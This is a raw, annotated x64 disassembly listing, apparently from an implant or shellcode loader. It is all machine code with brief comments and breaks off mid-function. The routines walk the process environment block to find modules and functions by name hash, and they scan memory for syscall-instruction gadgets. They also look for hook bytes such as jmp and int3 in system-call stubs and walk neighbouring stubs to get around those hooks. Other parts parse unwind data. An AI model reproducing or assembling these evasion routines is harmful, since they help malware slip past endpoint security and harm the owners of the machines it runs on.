000006d6: 5b                         pop rbx
000006d7: 5e                         pop rsi
000006d8: 5f                         pop rdi
000006d9: 41 5c                      pop r12
000006db: 41 5d                      pop r13
000006dd: 41 5e                      pop r14
000006df: 41 5f                      pop r15
000006e1: 5d                         pop rbp
000006e2: c3                         ret
000006e3: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000006e8: 4c 89 f1                   mov rcx, r14
000006eb: 4c 89 74 24 48             mov qword ptr [rsp + 0x48], r14
000006f0: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
000006f9: 48 c7 44 24 40 00 00 00 00 mov qword ptr [rsp + 0x40], 0
00000702: e8 a9 2f 00 00             call 0x36b0
00000707: 4c 89 f1                   mov rcx, r14
0000070a: 66 89 44 24 40             mov word ptr [rsp + 0x40], ax
0000070f: e8 9c 2f 00 00             call 0x36b0
00000714: 48 8d 54 24 40             lea rdx, [rsp + 0x40]
00000719: 45 31 c0                   xor r8d, r8d
0000071c: 4c 89 e1                   mov rcx, r12
0000071f: 83 c0 01                   add eax, 1
00000722: 4c 8d 4c 24 38             lea r9, [rsp + 0x38]
00000727: 66 89 44 24 42             mov word ptr [rsp + 0x42], ax
0000072c: 48 8b 45 10                mov rax, qword ptr [rbp + 0x10]
00000730: ff 90 38 01 00 00          call qword ptr [rax + 0x138]
00000736: 48 8b 44 24 38             mov rax, qword ptr [rsp + 0x38]
0000073b: eb 95                      jmp 0x6d2
0000073d: 90                         nop
0000073e: 90                         nop
0000073f: 90                         nop
00000740: 48 85 c9                   test rcx, rcx
00000743: 74 7d                      je 0x7c2
00000745: 56                         push rsi
00000746: 48 89 d6                   mov rsi, rdx
00000749: 48 8d 81 00 10 00 00       lea rax, [rcx + 0x1000]
00000750: 53                         push rbx
00000751: 48 63 51 3c                movsxd rdx, dword ptr [rcx + 0x3c]
00000755: 44 8b 5c 0a 1c             mov r11d, dword ptr [rdx + rcx + 0x1c]
0000075a: 49 01 c3                   add r11, rax
0000075d: 4c 39 d8                   cmp rax, r11
00000760: 73 5b                      jae 0x7bd
00000762: 0f b6 89 00 10 00 00       movzx ecx, byte ptr [rcx + 0x1000]
00000769: 0f b6 16                   movzx edx, byte ptr [rsi]
0000076c: eb 0c                      jmp 0x77a
0000076e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000770: 41 38 d2                   cmp r10b, dl
00000773: 74 33                      je 0x7a8
00000775: 4c 39 d8                   cmp rax, r11
00000778: 73 43                      jae 0x7bd
0000077a: 48 89 c3                   mov rbx, rax
0000077d: 48 83 c0 01                add rax, 1
00000781: 41 89 ca                   mov r10d, ecx
00000784: 0f b6 08                   movzx ecx, byte ptr [rax]
00000787: 41 83 f8 02                cmp r8d, 2
0000078b: 75 e3                      jne 0x770
0000078d: 41 38 d2                   cmp r10b, dl
00000790: 75 e3                      jne 0x775
00000792: 3a 4e 01                   cmp cl, byte ptr [rsi + 1]
00000795: 75 de                      jne 0x775
00000797: 49 89 19                   mov qword ptr [r9], rbx
0000079a: b8 01 00 00 00             mov eax, 1
0000079f: 5b                         pop rbx
000007a0: 5e                         pop rsi
000007a1: c3                         ret
000007a2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000007a8: 3a 4e 01                   cmp cl, byte ptr [rsi + 1]
000007ab: 75 c8                      jne 0x775
000007ad: 44 0f b6 56 02             movzx r10d, byte ptr [rsi + 2]
000007b2: 44 38 50 01                cmp byte ptr [rax + 1], r10b
000007b6: 74 df                      je 0x797
000007b8: 4c 39 d8                   cmp rax, r11
000007bb: 72 bd                      jb 0x77a
000007bd: 31 c0                      xor eax, eax
000007bf: 5b                         pop rbx
000007c0: 5e                         pop rsi
000007c1: c3                         ret
000007c2: 31 c0                      xor eax, eax
000007c4: c3                         ret
000007c5: 90                         nop
000007c6: 90                         nop
000007c7: 90                         nop
000007c8: 90                         nop
000007c9: 90                         nop
000007ca: 90                         nop
000007cb: 90                         nop
000007cc: 90                         nop
000007cd: 90                         nop
000007ce: 90                         nop
000007cf: 90                         nop
; --- PEB module lookup by uppercase UTF-16LE module-name hash ---
000007d0: 55                         push rbp
000007d1: 48 89 e5                   mov rbp, rsp
000007d4: 41 55                      push r13
000007d6: 41 54                      push r12
000007d8: 57                         push rdi
000007d9: 56                         push rsi
000007da: 53                         push rbx
000007db: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
000007df: 48 81 ec 90 00 00 00       sub rsp, 0x90
000007e6: 65 48 8b 04 25 60 00 00 00 mov rax, qword ptr gs:[0x60]
000007ef: 48 8b 40 18                mov rax, qword ptr [rax + 0x18]
000007f3: 4c 8b 68 10                mov r13, qword ptr [rax + 0x10]
000007f7: 4d 85 ed                   test r13, r13
000007fa: 0f 84 10 01 00 00          je 0x910
00000800: 48 89 ce                   mov rsi, rcx
00000803: 89 d3                      mov ebx, edx
00000805: 48 8d 7c 24 20             lea rdi, [rsp + 0x20]
0000080a: 45 89 c4                   mov r12d, r8d
0000080d: eb 1e                      jmp 0x82d
0000080f: 90                         nop
00000810: 4c 89 c1                   mov rcx, r8
00000813: e8 08 0b 00 00             call 0x1320
00000818: 39 d8                      cmp eax, ebx
0000081a: 0f 84 ff 00 00 00          je 0x91f
00000820: 4d 8b 6d 00                mov r13, qword ptr [r13]
00000824: 4d 85 ed                   test r13, r13
00000827: 0f 84 e3 00 00 00          je 0x910
0000082d: 49 83 7d 30 00             cmp qword ptr [r13 + 0x30], 0
00000832: 0f 84 d8 00 00 00          je 0x910
00000838: 4d 8b 45 60                mov r8, qword ptr [r13 + 0x60]
0000083c: 4d 85 c0                   test r8, r8
0000083f: 0f 84 cb 00 00 00          je 0x910
00000845: 85 db                      test ebx, ebx
00000847: 75 c7                      jne 0x810
00000849: 45 0f b7 4d 58             movzx r9d, word ptr [r13 + 0x58]
0000084e: 48 c7 44 24 20 00 00 00 00 mov qword ptr [rsp + 0x20], 0
00000857: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
00000860: 48 c7 44 24 30 00 00 00 00 mov qword ptr [rsp + 0x30], 0
00000869: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
00000872: 48 c7 44 24 40 00 00 00 00 mov qword ptr [rsp + 0x40], 0
0000087b: 48 c7 44 24 48 00 00 00 00 mov qword ptr [rsp + 0x48], 0
00000884: 48 c7 44 24 50 00 00 00 00 mov qword ptr [rsp + 0x50], 0
0000088d: 48 c7 44 24 58 00 00 00 00 mov qword ptr [rsp + 0x58], 0
00000896: 48 c7 44 24 60 00 00 00 00 mov qword ptr [rsp + 0x60], 0
0000089f: 48 c7 44 24 68 00 00 00 00 mov qword ptr [rsp + 0x68], 0
000008a8: 48 c7 44 24 70 00 00 00 00 mov qword ptr [rsp + 0x70], 0
000008b1: 48 c7 44 24 78 00 00 00 00 mov qword ptr [rsp + 0x78], 0
000008ba: c7 84 24 80 00 00 00 00 00 00 00 mov dword ptr [rsp + 0x80], 0
000008c5: 45 85 c9                   test r9d, r9d
000008c8: 74 20                      je 0x8ea
000008ca: 31 c9                      xor ecx, ecx
000008cc: 31 d2                      xor edx, edx
000008ce: 31 c0                      xor eax, eax
000008d0: 48 63 d2                   movsxd rdx, edx
000008d3: 83 c1 01                   add ecx, 1
000008d6: 41 0f b6 14 10             movzx edx, byte ptr [r8 + rdx]
000008db: 88 54 04 20                mov byte ptr [rsp + rax + 0x20], dl
000008df: 0f b7 c1                   movzx eax, cx
000008e2: 8d 14 00                   lea edx, [rax + rax]
000008e5: 44 39 ca                   cmp edx, r9d
000008e8: 7c e6                      jl 0x8d0
000008ea: 48 89 fa                   mov rdx, rdi
000008ed: 48 89 f1                   mov rcx, rsi
000008f0: e8 eb 02 00 00             call 0xbe0
000008f5: 85 c0                      test eax, eax
000008f7: 0f 84 23 ff ff ff          je 0x820
000008fd: 49 8b 45 30                mov rax, qword ptr [r13 + 0x30]
00000901: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00000905: 5b                         pop rbx
00000906: 5e                         pop rsi
00000907: 5f                         pop rdi
00000908: 41 5c                      pop r12
0000090a: 41 5d                      pop r13
0000090c: 5d                         pop rbp
0000090d: c3                         ret
0000090e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000910: 31 c0                      xor eax, eax
00000912: 48 8d 65 d8                lea rsp, [rbp - 0x28]
00000916: 5b                         pop rbx
00000917: 5e                         pop rsi
00000918: 5f                         pop rdi
00000919: 41 5c                      pop r12
0000091b: 41 5d                      pop r13
0000091d: 5d                         pop rbp
0000091e: c3                         ret
0000091f: 45 85 e4                   test r12d, r12d
00000922: 74 d9                      je 0x8fd
00000924: 49 8b 45 50                mov rax, qword ptr [r13 + 0x50]
00000928: eb e8                      jmp 0x912
0000092a: 90                         nop
0000092b: 90                         nop
0000092c: 90                         nop
0000092d: 90                         nop
0000092e: 90                         nop
0000092f: 90                         nop
00000930: 65 48 8b 04 25 60 00 00 00 mov rax, qword ptr gs:[0x60]
00000939: 48 8b 40 18                mov rax, qword ptr [rax + 0x18]
0000093d: eb 05                      jmp 0x944
0000093f: 90                         nop
00000940: 48 83 e8 01                sub rax, 1
00000944: 66 81 38 4d 5a             cmp word ptr [rax], 0x5a4d   ; literal "MZ"
00000949: 75 f5                      jne 0x940
0000094b: 48 63 50 3c                movsxd rdx, dword ptr [rax + 0x3c]
0000094f: 48 8d 4a c0                lea rcx, [rdx - 0x40]
00000953: 48 81 f9 bf 03 00 00       cmp rcx, 0x3bf
0000095a: 77 e4                      ja 0x940
0000095c: 81 3c 10 50 45 00 00       cmp dword ptr [rax + rdx], 0x4550
00000963: 75 db                      jne 0x940
00000965: c3                         ret
00000966: 90                         nop
00000967: 90                         nop
00000968: 90                         nop
00000969: 90                         nop
0000096a: 90                         nop
0000096b: 90                         nop
0000096c: 90                         nop
0000096d: 90                         nop
0000096e: 90                         nop
0000096f: 90                         nop
00000970: 55                         push rbp
00000971: 49 89 ca                   mov r10, rcx
00000974: 57                         push rdi
00000975: 56                         push rsi
00000976: 53                         push rbx
00000977: 48 89 d3                   mov rbx, rdx
0000097a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000980: 45 8b 52 08                mov r10d, dword ptr [r10 + 8]
00000984: 49 01 da                   add r10, rbx
00000987: 41 0f b6 3a                movzx edi, byte ptr [r10]
0000098b: 41 0f b6 52 02             movzx edx, byte ptr [r10 + 2]
00000990: 40 c0 ef 03                shr dil, 3
00000994: 48 89 d5                   mov rbp, rdx
00000997: 83 e7 04                   and edi, 4
0000099a: 85 d2                      test edx, edx
0000099c: 0f 84 be 00 00 00          je 0xa60
000009a2: 45 31 db                   xor r11d, r11d
000009a5: 31 c9                      xor ecx, ecx
000009a7: eb 12                      jmp 0x9bb
000009a9: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000009b0: 41 83 c3 08                add r11d, 8
000009b4: 44 89 c9                   mov ecx, r9d
000009b7: 39 ca                      cmp edx, ecx
000009b9: 76 28                      jbe 0x9e3
000009bb: 89 c8                      mov eax, ecx
000009bd: 44 8d 49 01                lea r9d, [rcx + 1]
000009c1: 41 0f b6 44 42 05          movzx eax, byte ptr [r10 + rax*2 + 5]
000009c7: 41 89 c0                   mov r8d, eax
000009ca: 41 c0 e8 04                shr r8b, 4
000009ce: 45 0f b6 c0                movzx r8d, r8b
000009d2: 83 e0 0f                   and eax, 0xf
000009d5: 74 d9                      je 0x9b0
000009d7: 83 f8 04                   cmp eax, 4
000009da: 75 24                      jne 0xa00
000009dc: 83 c1 02                   add ecx, 2
000009df: 39 ca                      cmp edx, ecx
000009e1: 77 d8                      ja 0x9bb
000009e3: 40 84 ff                   test dil, dil
000009e6: 74 66                      je 0xa4e
000009e8: 48 8d 4c 2d 04             lea rcx, [rbp + rbp + 4]
000009ed: 40 f6 c5 01                test bpl, 1
000009f1: 74 08                      je 0x9fb
000009f3: 83 c2 01                   add edx, 1
000009f6: 48 8d 4c 12 04             lea rcx, [rdx + rdx + 4]
000009fb: 49 01 ca                   add r10, rcx
000009fe: eb 80                      jmp 0x980
00000a00: 83 f8 02                   cmp eax, 2
00000a03: 75 0a                      jne 0xa0f
00000a05: 47 8d 5c c3 08             lea r11d, [r11 + r8*8 + 8]
00000a0a: 44 89 c9                   mov ecx, r9d
00000a0d: eb a8                      jmp 0x9b7
00000a0f: 83 f8 01                   cmp eax, 1
00000a12: 75 f6                      jne 0xa0a
00000a14: 44 89 c8                   mov eax, r9d
00000a17: 41 0f b7 74 42 04          movzx esi, word ptr [r10 + rax*2 + 4]
00000a1d: 45 85 c0                   test r8d, r8d
00000a20: 75 16                      jne 0xa38
00000a22: 8d 04 f5 00 00 00 00       lea eax, [rsi*8]
00000a29: 41 01 c3                   add r11d, eax
00000a2c: 41 8d 49 01                lea ecx, [r9 + 1]
00000a30: eb 85                      jmp 0x9b7
00000a32: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000a38: 8d 41 02                   lea eax, [rcx + 2]
00000a3b: 49 89 c1                   mov r9, rax
00000a3e: 41 0f b7 44 42 04          movzx eax, word ptr [r10 + rax*2 + 4]
00000a44: c1 e0 10                   shl eax, 0x10
00000a47: 01 f0                      add eax, esi
00000a49: eb de                      jmp 0xa29
00000a4b: 45 31 db                   xor r11d, r11d
00000a4e: 5b                         pop rbx
00000a4f: 44 89 d8                   mov eax, r11d
00000a52: 5e                         pop rsi
00000a53: 5f                         pop rdi
00000a54: 5d                         pop rbp
00000a55: c3                         ret
00000a56: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00000a60: 40 84 ff                   test dil, dil
00000a63: 74 e6                      je 0xa4b
00000a65: b9 04 00 00 00             mov ecx, 4
00000a6a: eb 8f                      jmp 0x9fb
00000a6c: 90                         nop
00000a6d: 90                         nop
00000a6e: 90                         nop
00000a6f: 90                         nop
00000a70: 44 0f b6 01                movzx r8d, byte ptr [rcx]
00000a74: 41 81 f8 cc 00 00 00       cmp r8d, 0xcc
00000a7b: 74 53                      je 0xad0
00000a7d: 41 81 f8 c3 00 00 00       cmp r8d, 0xc3
00000a84: 75 1f                      jne 0xaa5
00000a86: eb 48                      jmp 0xad0
00000a88: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000a90: 48 83 c1 01                add rcx, 1
00000a94: 3d c3 00 00 00             cmp eax, 0xc3
00000a99: 74 35                      je 0xad0
00000a9b: 3d cc 00 00 00             cmp eax, 0xcc
00000aa0: 74 2e                      je 0xad0
00000aa2: 41 89 c0                   mov r8d, eax
00000aa5: 41 81 f8 e8 00 00 00       cmp r8d, 0xe8
00000aac: 74 2a                      je 0xad8
00000aae: 0f b6 41 01                movzx eax, byte ptr [rcx + 1]
00000ab2: 89 c2                      mov edx, eax
00000ab4: 41 81 f8 ff 00 00 00       cmp r8d, 0xff
00000abb: 75 d3                      jne 0xa90
00000abd: 3c 15                      cmp al, 0x15
00000abf: 74 1c                      je 0xadd
00000ac1: 83 e2 fd                   and edx, 0xfffffffd
00000ac4: 80 fa d0                   cmp dl, 0xd0
00000ac7: 75 c7                      jne 0xa90
00000ac9: 48 8d 41 02                lea rax, [rcx + 2]
00000acd: c3                         ret
00000ace: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000ad0: 31 c0                      xor eax, eax
00000ad2: c3                         ret
00000ad3: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000ad8: 48 8d 41 05                lea rax, [rcx + 5]
00000adc: c3                         ret
00000add: 48 8d 41 06                lea rax, [rcx + 6]
00000ae1: c3                         ret
00000ae2: 90                         nop
00000ae3: 90                         nop
00000ae4: 90                         nop
00000ae5: 90                         nop
00000ae6: 90                         nop
00000ae7: 90                         nop
00000ae8: 90                         nop
00000ae9: 90                         nop
00000aea: 90                         nop
00000aeb: 90                         nop
00000aec: 90                         nop
00000aed: 90                         nop
00000aee: 90                         nop
00000aef: 90                         nop
00000af0: 48 8d 41 14                lea rax, [rcx + 0x14]
00000af4: eb 13                      jmp 0xb09
00000af6: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00000b00: 48 83 c1 01                add rcx, 1
00000b04: 48 39 c8                   cmp rax, rcx
00000b07: 74 17                      je 0xb20
00000b09: 80 39 0f                   cmp byte ptr [rcx], 0xf
00000b0c: 75 f2                      jne 0xb00
00000b0e: 80 79 01 05                cmp byte ptr [rcx + 1], 5
00000b12: 75 ec                      jne 0xb00
00000b14: 80 79 02 c3                cmp byte ptr [rcx + 2], 0xc3
00000b18: 75 e6                      jne 0xb00
00000b1a: 48 89 c8                   mov rax, rcx
00000b1d: c3                         ret
00000b1e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000b20: 31 c0                      xor eax, eax
00000b22: c3                         ret
00000b23: 90                         nop
00000b24: 90                         nop
00000b25: 90                         nop
00000b26: 90                         nop
00000b27: 90                         nop
00000b28: 90                         nop
00000b29: 90                         nop
00000b2a: 90                         nop
00000b2b: 90                         nop
00000b2c: 90                         nop
00000b2d: 90                         nop
00000b2e: 90                         nop
00000b2f: 90                         nop
00000b30: 65 48 8b 04 25 00 01 00 00 mov rax, qword ptr gs:[0x100]
00000b39: 48 85 c0                   test rax, rax
00000b3c: 0f 95 c0                   setne al
00000b3f: 0f b6 c0                   movzx eax, al
00000b42: c3                         ret
00000b43: 90                         nop
00000b44: 90                         nop
00000b45: 90                         nop
00000b46: 90                         nop
00000b47: 90                         nop
00000b48: 90                         nop
00000b49: 90                         nop
00000b4a: 90                         nop
00000b4b: 90                         nop
00000b4c: 90                         nop
00000b4d: 90                         nop
00000b4e: 90                         nop
00000b4f: 90                         nop
00000b50: 48 85 d2                   test rdx, rdx
00000b53: 74 0b                      je 0xb60
00000b55: e9 16 00 00 00             jmp 0xb70   ; GAS-encoding override (exact bytes)
00000b5a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000b60: 31 c0                      xor eax, eax
00000b62: c3                         ret
00000b63: 90                         nop
00000b64: 90                         nop
00000b65: 90                         nop
00000b66: 90                         nop
00000b67: 90                         nop
00000b68: 90                         nop
00000b69: 90                         nop
00000b6a: 90                         nop
00000b6b: 90                         nop
00000b6c: 90                         nop
00000b6d: 90                         nop
00000b6e: 90                         nop
00000b6f: 90                         nop
00000b70: 41 54                      push r12
00000b72: 49 89 d4                   mov r12, rdx
00000b75: 53                         push rbx
00000b76: 48 83 ec 38                sub rsp, 0x38
00000b7a: 48 8b 81 60 01 00 00       mov rax, qword ptr [rcx + 0x160]
00000b81: 48 85 c0                   test rax, rax
00000b84: 74 3a                      je 0xbc0
00000b86: 4c 89 e1                   mov rcx, r12
00000b89: 48 8d 54 24 28             lea rdx, [rsp + 0x28]
00000b8e: 45 31 c0                   xor r8d, r8d
00000b91: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
00000b9a: ff d0                      call rax
00000b9c: 48 89 c1                   mov rcx, rax
00000b9f: 31 c0                      xor eax, eax
00000ba1: 48 85 c9                   test rcx, rcx
00000ba4: 74 0a                      je 0xbb0
00000ba6: 48 8b 54 24 28             mov rdx, qword ptr [rsp + 0x28]
00000bab: e8 c0 fd ff ff             call 0x970
00000bb0: 48 83 c4 38                add rsp, 0x38
00000bb4: 5b                         pop rbx
00000bb5: 41 5c                      pop r12
00000bb7: c3                         ret
00000bb8: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000bc0: 4c 8b 81 d8 00 00 00       mov r8, qword ptr [rcx + 0xd8]
00000bc7: ba 57 ba 75 57             mov edx, 0x5775ba57   ; API hash 0x5775ba57 -> RtlLookupFunctionEntry
00000bcc: 48 89 cb                   mov rbx, rcx
00000bcf: e8 3c fa ff ff             call 0x610
00000bd4: 48 89 83 60 01 00 00       mov qword ptr [rbx + 0x160], rax
00000bdb: eb a9                      jmp 0xb86
00000bdd: 90                         nop
00000bde: 90                         nop
00000bdf: 90                         nop
00000be0: 48 85 c9                   test rcx, rcx
00000be3: 0f 84 c7 01 00 00          je 0xdb0
00000be9: 48 85 d2                   test rdx, rdx
00000bec: 0f 84 be 01 00 00          je 0xdb0
00000bf2: 55                         push rbp
00000bf3: 48 89 e5                   mov rbp, rsp
00000bf6: 57                         push rdi
00000bf7: 56                         push rsi
00000bf8: 53                         push rbx
00000bf9: 48 89 cb                   mov rbx, rcx
00000bfc: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00000c00: 48 81 ec 00 01 00 00       sub rsp, 0x100
00000c07: e8 c4 2a 00 00             call 0x36d0
00000c0c: 48 89 c6                   mov rsi, rax
00000c0f: 48 89 d1                   mov rcx, rdx
00000c12: e8 b9 2a 00 00             call 0x36d0
00000c17: 85 f6                      test esi, esi
00000c19: 0f 8e a1 01 00 00          jle 0xdc0
00000c1f: 8d 7e ff                   lea edi, [rsi - 1]
00000c22: 45 31 c0                   xor r8d, r8d
00000c25: 4c 8d 4c 24 20             lea r9, [rsp + 0x20]
00000c2a: eb 07                      jmp 0xc33
00000c2c: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000c30: 49 89 c8                   mov r8, rcx
00000c33: 42 0f b6 0c 03             movzx ecx, byte ptr [rbx + r8]
00000c38: 44 8d 59 bf                lea r11d, [rcx - 0x41]
00000c3c: 44 8d 51 20                lea r10d, [rcx + 0x20]
00000c40: 41 80 fb 1a                cmp r11b, 0x1a
00000c44: 41 0f 42 ca                cmovb ecx, r10d
00000c48: 43 88 0c 01                mov byte ptr [r9 + r8], cl
00000c4c: 49 8d 48 01                lea rcx, [r8 + 1]
00000c50: 4c 39 c7                   cmp rdi, r8
00000c53: 75 db                      jne 0xc30
00000c55: 4c 8d 94 24 90 00 00 00    lea r10, [rsp + 0x90]
00000c5d: 85 c0                      test eax, eax
00000c5f: 7e 3a                      jle 0xc9b
00000c61: 8d 78 ff                   lea edi, [rax - 1]
00000c64: 45 31 c0                   xor r8d, r8d
00000c67: 4c 8d 94 24 90 00 00 00    lea r10, [rsp + 0x90]
00000c6f: eb 0a                      jmp 0xc7b
00000c71: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000c78: 49 89 c8                   mov r8, rcx
00000c7b: 42 0f b6 0c 02             movzx ecx, byte ptr [rdx + r8]
00000c80: 8d 59 bf                   lea ebx, [rcx - 0x41]
00000c83: 44 8d 59 20                lea r11d, [rcx + 0x20]
00000c87: 80 fb 1a                   cmp bl, 0x1a
00000c8a: 41 0f 42 cb                cmovb ecx, r11d
00000c8e: 43 88 0c 02                mov byte ptr [r10 + r8], cl
00000c92: 49 8d 48 01                lea rcx, [r8 + 1]
00000c96: 4c 39 c7                   cmp rdi, r8
00000c99: 75 dd                      jne 0xc78
00000c9b: 48 63 f6                   movsxd rsi, esi
00000c9e: 48 98                      cdqe
00000ca0: 4c 89 d1                   mov rcx, r10
00000ca3: 4c 89 ca                   mov rdx, r9
00000ca6: c6 44 34 20 00             mov byte ptr [rsp + rsi + 0x20], 0
00000cab: c6 84 04 90 00 00 00 00    mov byte ptr [rsp + rax + 0x90], 0
00000cb3: eb 0c                      jmp 0xcc1
00000cb5: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000cb8: 44 38 c0                   cmp al, r8b
00000cbb: 0f 85 cf 00 00 00          jne 0xd90
00000cc1: 0f b6 02                   movzx eax, byte ptr [rdx]
00000cc4: 48 83 c2 01                add rdx, 1
00000cc8: 48 83 c1 01                add rcx, 1
00000ccc: 44 0f b6 41 ff             movzx r8d, byte ptr [rcx - 1]
00000cd1: 84 c0                      test al, al
00000cd3: 75 e3                      jne 0xcb8
00000cd5: 41 0f b6 c0                movzx eax, r8b
00000cd9: f7 d8                      neg eax
00000cdb: 41 bb 01 00 00 00          mov r11d, 1
00000ce1: 85 c0                      test eax, eax
00000ce3: 74 5d                      je 0xd42
00000ce5: 44 0f b6 84 24 90 00 00 00 movzx r8d, byte ptr [rsp + 0x90]
00000cee: 45 84 c0                   test r8b, r8b
00000cf1: 74 4f                      je 0xd42
00000cf3: 0f b6 5c 24 20             movzx ebx, byte ptr [rsp + 0x20]
00000cf8: 84 db                      test bl, bl
00000cfa: 74 46                      je 0xd42
00000cfc: 89 d8                      mov eax, ebx
00000cfe: 4d 89 cb                   mov r11, r9
00000d01: eb 12                      jmp 0xd15
00000d03: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000d08: 41 0f b6 43 01             movzx eax, byte ptr [r11 + 1]
00000d0d: 49 83 c3 01                add r11, 1
00000d11: 84 c0                      test al, al
00000d13: 74 49                      je 0xd5e
00000d15: 41 38 c0                   cmp r8b, al
00000d18: 75 ee                      jne 0xd08
00000d1a: 4c 89 d8                   mov rax, r11
00000d1d: 44 89 c1                   mov ecx, r8d
00000d20: 4c 89 d2                   mov rdx, r10
00000d23: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000d28: 48 83 c0 01                add rax, 1
00000d2c: 48 83 c2 01                add rdx, 1
00000d30: 3a 48 ff                   cmp cl, byte ptr [rax - 1]
00000d33: 75 d3                      jne 0xd08
00000d35: 0f b6 0a                   movzx ecx, byte ptr [rdx]
00000d38: 84 c9                      test cl, cl
00000d3a: 75 ec                      jne 0xd28
00000d3c: 41 bb 01 00 00 00          mov r11d, 1
00000d42: 48 8d 65 e8                lea rsp, [rbp - 0x18]
00000d46: 44 89 d8                   mov eax, r11d
00000d49: 5b                         pop rbx
00000d4a: 5e                         pop rsi
00000d4b: 5f                         pop rdi
00000d4c: 5d                         pop rbp
00000d4d: c3                         ret
00000d4e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00000d50: 45 0f b6 42 01             movzx r8d, byte ptr [r10 + 1]
00000d55: 49 83 c2 01                add r10, 1
00000d59: 45 84 c0                   test r8b, r8b
00000d5c: 74 3a                      je 0xd98
00000d5e: 44 38 c3                   cmp bl, r8b
00000d61: 75 ed                      jne 0xd50
00000d63: 4c 89 d0                   mov rax, r10
00000d66: 89 d9                      mov ecx, ebx
00000d68: 4c 89 ca                   mov rdx, r9
00000d6b: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000d70: 48 83 c0 01                add rax, 1
00000d74: 48 83 c2 01                add rdx, 1
00000d78: 38 48 ff                   cmp byte ptr [rax - 1], cl
00000d7b: 75 d3                      jne 0xd50
00000d7d: 0f b6 0a                   movzx ecx, byte ptr [rdx]
00000d80: 84 c9                      test cl, cl
00000d82: 75 ec                      jne 0xd70
00000d84: eb b6                      jmp 0xd3c
00000d86: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00000d90: 44 29 c0                   sub eax, r8d
00000d93: e9 43 ff ff ff             jmp 0xcdb
00000d98: 48 8d 65 e8                lea rsp, [rbp - 0x18]
00000d9c: 45 31 db                   xor r11d, r11d
00000d9f: 5b                         pop rbx
00000da0: 44 89 d8                   mov eax, r11d
00000da3: 5e                         pop rsi
00000da4: 5f                         pop rdi
00000da5: 5d                         pop rbp
00000da6: c3                         ret
00000da7: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000db0: 45 31 db                   xor r11d, r11d
00000db3: 44 89 d8                   mov eax, r11d
00000db6: c3                         ret
00000db7: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000dc0: 4c 8d 4c 24 20             lea r9, [rsp + 0x20]
00000dc5: e9 8b fe ff ff             jmp 0xc55
00000dca: 90                         nop
00000dcb: 90                         nop
00000dcc: 90                         nop
00000dcd: 90                         nop
00000dce: 90                         nop
00000dcf: 90                         nop
00000dd0: 80 79 ff cc                cmp byte ptr [rcx - 1], 0xcc
00000dd4: 74 48                      je 0xe1e
00000dd6: 45 85 c0                   test r8d, r8d
00000dd9: 74 1d                      je 0xdf8
00000ddb: 44 0f b6 41 03             movzx r8d, byte ptr [rcx + 3]
00000de0: 44 0f b6 09                movzx r9d, byte ptr [rcx]
00000de4: 41 80 f8 e9                cmp r8b, 0xe9
00000de8: 74 06                      je 0xdf0
00000dea: 41 80 f9 e9                cmp r9b, 0xe9
00000dee: 75 38                      jne 0xe28
00000df0: 83 c2 01                   add edx, 1
00000df3: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000df8: 48 89 c8                   mov rax, rcx
00000dfb: 44 0f b6 41 e3             movzx r8d, byte ptr [rcx - 0x1d]
00000e00: 48 83 e9 20                sub rcx, 0x20
00000e04: 44 0f b6 48 e0             movzx r9d, byte ptr [rax - 0x20]
00000e09: 41 80 f8 e9                cmp r8b, 0xe9
00000e0d: 74 06                      je 0xe15
00000e0f: 41 80 f9 e9                cmp r9b, 0xe9
00000e13: 75 13                      jne 0xe28
00000e15: 83 c2 01                   add edx, 1
00000e18: 80 78 df cc                cmp byte ptr [rax - 0x21], 0xcc
00000e1c: 75 da                      jne 0xdf8
00000e1e: 31 c0                      xor eax, eax
00000e20: c3                         ret
00000e21: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000e28: 31 c0                      xor eax, eax
00000e2a: 41 80 f9 4c                cmp r9b, 0x4c
00000e2e: 74 08                      je 0xe38
